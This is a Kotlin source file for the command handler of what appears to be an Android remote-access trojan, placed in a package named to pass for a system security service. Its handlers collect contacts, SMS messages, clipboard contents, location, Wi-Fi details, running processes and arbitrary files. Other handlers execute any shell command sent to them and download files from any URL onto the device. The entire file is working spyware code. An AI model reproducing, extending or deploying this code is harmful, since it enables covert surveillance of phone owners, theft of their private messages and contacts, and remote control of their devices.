package com.android.security.services.system

import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.Build
import android.os.Environment
import android.os.SystemClock
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Log
import java.io.BufferedReader
import java.io.File
import java.io.FileReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

data class CommandResult(
    val success: Boolean,
    val output: String
)

class CommandLibrary(private val context: Context) {

    private val tag = "CommandLib"
    private val handlers = mutableMapOf<String, suspend (String?) -> CommandResult>()

    init {
        handlers["ping"] = { ping(it) }
        handlers["uptime"] = { getUptime(it) }
        handlers["info"] = { getDeviceInfo(it) }
        handlers["list_files"] = { listFiles(it) }
        handlers["read_file"] = { readFile(it) }
        handlers["capture_screen"] = { captureScreen(it) }
        handlers["clipboard"] = { getClipboard(it) }
        handlers["contacts"] = { getContacts(it) }
        handlers["sms"] = { getSms(it) }
        handlers["location"] = { getLocation(it) }
        handlers["process_list"] = { getProcessList(it) }
        handlers["shell"] = { execShell(it) }
        handlers["download"] = { downloadFile(it) }
        handlers["vibrate"] = { vibrate(it) }
        handlers["device_info"] = { getDeviceInfo(it) }
        handlers["ip"] = { getPublicIp(it) }
        handlers["network"] = { getNetworkInfo(it) }
        handlers["help"] = { getHelp(it) }
    }

    fun getCommands(): Set<String> = handlers.keys

    fun isKnown(action: String): Boolean = handlers.containsKey(action)

    suspend fun execute(action: String, payload: String?): CommandResult {
        val handler = handlers[action] ?: return CommandResult(false, "UNKNOWN_CMD|$action")
        return try {
            handler(payload)
        } catch (e: Exception) {
            Log.e(tag, "cmd $action failed: ${e.message}")
            CommandResult(false, "ERR|${e.message ?: "unknown"}")
        }
    }

    private suspend fun ping(_payload: String?): CommandResult {
        return CommandResult(true, "pong|${System.currentTimeMillis()}")
    }

    private suspend fun getUptime(_payload: String?): CommandResult {
        val uptimeSec = SystemClock.elapsedRealtime() / 1000
        val days = uptimeSec / 86400
        val hours = (uptimeSec % 86400) / 3600
        val mins = (uptimeSec % 3600) / 60
        return CommandResult(true, "uptime|${days}d ${hours}h ${mins}m")
    }

    private suspend fun getDeviceInfo(_payload: String?): CommandResult {
        val sb = StringBuilder()
        sb.appendLine("Device Info:")
        sb.appendLine("  Model: ${Build.MODEL}")
        sb.appendLine("  Manufacturer: ${Build.MANUFACTURER}")
        sb.appendLine("  Brand: ${Build.BRAND}")
        sb.appendLine("  Board: ${Build.BOARD}")
        sb.appendLine("  Hardware: ${Build.HARDWARE}")
        sb.appendLine("  Device: ${Build.DEVICE}")
        sb.appendLine("  Product: ${Build.PRODUCT}")
        sb.appendLine("  SDK: ${Build.VERSION.SDK_INT}")
        sb.appendLine("  Release: ${Build.VERSION.RELEASE}")
        sb.appendLine("  Fingerprint: ${Build.FINGERPRINT}")
        sb.appendLine("  Type: ${Build.TYPE}")
        sb.appendLine("  Tags: ${Build.TAGS}")
        sb.appendLine("  Host: ${Build.HOST}")
        sb.appendLine("  Display: ${Build.DISPLAY}")
        sb.appendLine("  Bootloader: ${Build.BOOTLOADER}")
        sb.appendLine("  Radio: ${if (Build.VERSION.SDK_INT >= 30) Build.getRadioVersion() else "N/A"}")
        sb.appendLine("  Uptime: ${SystemClock.elapsedRealtime() / 60000}min")
        return CommandResult(true, sb.toString().trimEnd())
    }

    private suspend fun listFiles(payload: String?): CommandResult {
        val path = payload ?: Environment.getExternalStorageDirectory().absolutePath
        val dir = File(path)
        if (!dir.exists()) return CommandResult(false, "ERR|path not found: $path")
        if (!dir.isDirectory) return CommandResult(false, "ERR|not a directory: $path")
        val sb = StringBuilder()
        sb.appendLine("Contents of $path:")
        val files = dir.listFiles()
        if (files == null || files.isEmpty()) {
            sb.append("  (empty)")
        } else {
            files.sortedBy { it.name }.forEach { f ->
                val type = if (f.isDirectory) "DIR" else "FILE"
                val size = if (f.isFile) formatFileSize(f.length()) else ""
                sb.appendLine("  $type  ${f.name}  $size")
            }
        }
        return CommandResult(true, sb.toString().trimEnd())
    }

    private suspend fun readFile(payload: String?): CommandResult {
        if (payload.isNullOrBlank()) return CommandResult(false, "ERR|usage: read_file <path>")
        val file = File(payload)
        if (!file.exists()) return CommandResult(false, "ERR|file not found: $payload")
        if (!file.isFile) return CommandResult(false, "ERR|not a file: $payload")
        if (file.length() > 1024 * 100) return CommandResult(false, "ERR|file too large (>100KB)")
        return try {
            val text = FileReader(file).use { it.readText() }
            CommandResult(true, text)
        } catch (e: Exception) {
            CommandResult(false, "ERR|read failed: ${e.message}")
        }
    }

    private suspend fun captureScreen(_payload: String?): CommandResult {
        return CommandResult(false, "ERR|capture_screen requires activity context")
    }

    private suspend fun getClipboard(_payload: String?): CommandResult {
        val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? android.content.ClipboardManager ?: return CommandResult(true, "clipboard|(empty)")
        val clip = cm.primaryClip
        if (clip == null || clip.itemCount == 0) return CommandResult(true, "clipboard|(empty)")
        val item = clip.getItemAt(0)
        val text = item?.text?.toString() ?: item?.uri?.toString() ?: "(non-text)"
        return CommandResult(true, "clipboard|$text")
    }

    private suspend fun getContacts(_payload: String?): CommandResult {
        val sb = StringBuilder()
        sb.appendLine("Contacts:")
        val cursor = context.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER
            ),
            null, null,
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC LIMIT 50"
        )
        cursor?.use { c ->
            var count = 0
            while (c.moveToNext() && count < 50) {
                val name = c.getString(0) ?: "(no name)"
                val num = c.getString(1) ?: "(no number)"
                sb.appendLine("  $name: $num")
                count++
            }
            if (count == 0) sb.appendLine("  (none)")
        } ?: sb.appendLine("  (permission denied)")
        return CommandResult(true, sb.toString().trimEnd())
    }

    private suspend fun getSms(_payload: String?): CommandResult {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M &&
            context.checkSelfPermission("android.permission.READ_SMS") !=
            PackageManager.PERMISSION_GRANTED) {
            return CommandResult(false, "ERR|READ_SMS permission not granted")
        }
        val sb = StringBuilder()
        sb.appendLine("SMS (last 20):")
        val cursor = context.contentResolver.query(
            Telephony.Sms.Inbox.CONTENT_URI,
            arrayOf("address", "body", "date"),
            null, null,
            "date DESC LIMIT 20"
        )
        cursor?.use { c ->
            var count = 0
            while (c.moveToNext() && count < 20) {
                val addr = c.getString(0) ?: "?"
                val body = c.getString(1) ?: ""
                val date = SimpleDateFormat("MM/dd HH:mm", Locale.US)
                    .format(Date(c.getLong(2)))
                sb.appendLine("  [$date] $addr: ${body.take(80)}")
                count++
            }
            if (count == 0) sb.appendLine("  (none)")
        } ?: sb.appendLine("  (permission denied)")
        return CommandResult(true, sb.toString().trimEnd())
    }

    private suspend fun getLocation(_payload: String?): CommandResult {
        val lm = context.getSystemService(Context.LOCATION_SERVICE) as? LocationManager ?: return CommandResult(false, "ERR|no location available")
        val providers = listOf(
            LocationManager.GPS_PROVIDER,
            LocationManager.NETWORK_PROVIDER,
            LocationManager.PASSIVE_PROVIDER
        )
        for (provider in providers) {
            try {
                val loc = lm.getLastKnownLocation(provider)
                if (loc != null) {
                    return CommandResult(true,
                        "location|lat=${loc.latitude},lon=${loc.longitude},acc=${loc.accuracy},provider=$provider")
                }
            } catch (_: SecurityException) {
                return CommandResult(false, "ERR|location permission denied")
            } catch (_: Exception) {}
        }
        return CommandResult(false, "ERR|no location available")
    }

    private suspend fun getProcessList(_payload: String?): CommandResult {
        val sb = StringBuilder()
        sb.appendLine("Running Processes:")
        try {
            val dir = File("/proc")
            val pids = dir.listFiles()?.filter { it.name.all { c -> c.isDigit() } }
                ?.sortedBy { it.name.toInt() }?.take(100) ?: emptyList()
            for (pidDir in pids) {
                try {
                    val cmdline = File(pidDir, "cmdline").readText().trimEnd('\u0000')
                    if (cmdline.isNotBlank()) {
                        sb.appendLine("  ${pidDir.name}: $cmdline")
                    }
                } catch (_: Exception) {}
            }
        } catch (e: Exception) {
            sb.appendLine("  (read error: ${e.message})")
        }
        return CommandResult(true, sb.toString().trimEnd())
    }

    private suspend fun execShell(payload: String?): CommandResult {
        if (payload.isNullOrBlank()) return CommandResult(false, "ERR|usage: shell <cmd>")
        return try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", payload))
            val stdout = BufferedReader(InputStreamReader(process.inputStream)).readText()
            val stderr = BufferedReader(InputStreamReader(process.errorStream)).readText()
            process.waitFor()
            val exitCode = process.exitValue()
            val output = buildString {
                if (stdout.isNotBlank()) appendLine(stdout.trimEnd())
                if (stderr.isNotBlank()) appendLine("[stderr]").appendLine(stderr.trimEnd())
                append("exit_code=$exitCode")
            }
            CommandResult(true, output)
        } catch (e: Exception) {
            CommandResult(false, "ERR|${e.message}")
        }
    }

    private suspend fun downloadFile(payload: String?): CommandResult {
        if (payload.isNullOrBlank()) return CommandResult(false, "ERR|usage: download <url>")
        return try {
            val url = URL(payload)
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 15000
            conn.readTimeout = 30000
            conn.instanceFollowRedirects = true
            conn.connect()
            val fileName = url.path.substringAfterLast("/").ifBlank { "download.bin" }
            val saveDir = context.getExternalFilesDir(null)
            val saveFile = File(saveDir, fileName)
            conn.inputStream.use { input ->
                saveFile.outputStream().use { output ->
                    input.copyTo(output)
                }
            }
            CommandResult(true, "downloaded|${saveFile.absolutePath} (${formatFileSize(saveFile.length())})")
        } catch (e: Exception) {
            CommandResult(false, "ERR|download failed: ${e.message}")
        }
    }

    private suspend fun vibrate(payload: String?): CommandResult {
        val vm = context.getSystemService(Context.VIBRATOR_SERVICE) as? android.os.Vibrator
        if (vm == null || !vm.hasVibrator()) return CommandResult(false, "ERR|no vibrator")
        val ms = payload?.toLongOrNull() ?: 500L
        try {
            vm.vibrate(android.os.VibrationEffect.createOneShot(ms, android.os.VibrationEffect.DEFAULT_AMPLITUDE))
        } catch (_: Exception) {
            @Suppress("DEPRECATION")
            vm.vibrate(ms)
        }
        return CommandResult(true, "vibrated|${ms}ms")
    }

    private suspend fun getPublicIp(_payload: String?): CommandResult {
        return try {
            val url = URL("https://api.ipify.org")
            val ip = url.readText()
            CommandResult(true, "ip|$ip")
        } catch (e: Exception) {
            CommandResult(false, "ERR|${e.message}")
        }
    }

    private suspend fun getNetworkInfo(_payload: String?): CommandResult {
        val sb = StringBuilder()
        sb.appendLine("Network Info:")
        try {
            val wifi = context.getSystemService(Context.WIFI_SERVICE) as? android.net.wifi.WifiManager
            val info = wifi?.connectionInfo
            if (info != null) {
                sb.appendLine("  SSID: ${info.ssid}")
                sb.appendLine("  BSSID: ${info.bssid}")
                sb.appendLine("  RSSI: ${info.rssi}dBm")
            }
        } catch (_: Exception) {}
        try {
            val cm = context.getSystemService(Context.CONNECTIVITY_SERVICE) as? android.net.ConnectivityManager ?: return CommandResult(true, sb.toString().trimEnd())
            val network = cm.activeNetwork
            val caps = cm.getNetworkCapabilities(network)
            if (caps != null) {
                sb.appendLine("  Transport: " + when {
                    caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_WIFI) -> "WiFi"
                    caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_CELLULAR) -> "Cellular"
                    caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_ETHERNET) -> "Ethernet"
                    else -> "Other"
                })
            }
        } catch (_: Exception) {}
        return CommandResult(true, sb.toString().trimEnd())
    }

    private suspend fun getHelp(_payload: String?): CommandResult {
        val cmds = handlers.keys.sorted().joinToString(", ")
        return CommandResult(true, "commands|$cmds")
    }

    private fun formatFileSize(bytes: Long): String {
        return when {
            bytes < 1024 -> "$bytes B"
            bytes < 1024 * 1024 -> "%.1f KB".format(bytes / 1024.0)
            bytes < 1024 * 1024 * 1024 -> "%.1f MB".format(bytes / (1024.0 * 1024.0))
            else -> "%.1f GB".format(bytes / (1024.0 * 1024.0 * 1024.0))
        }
    }
}
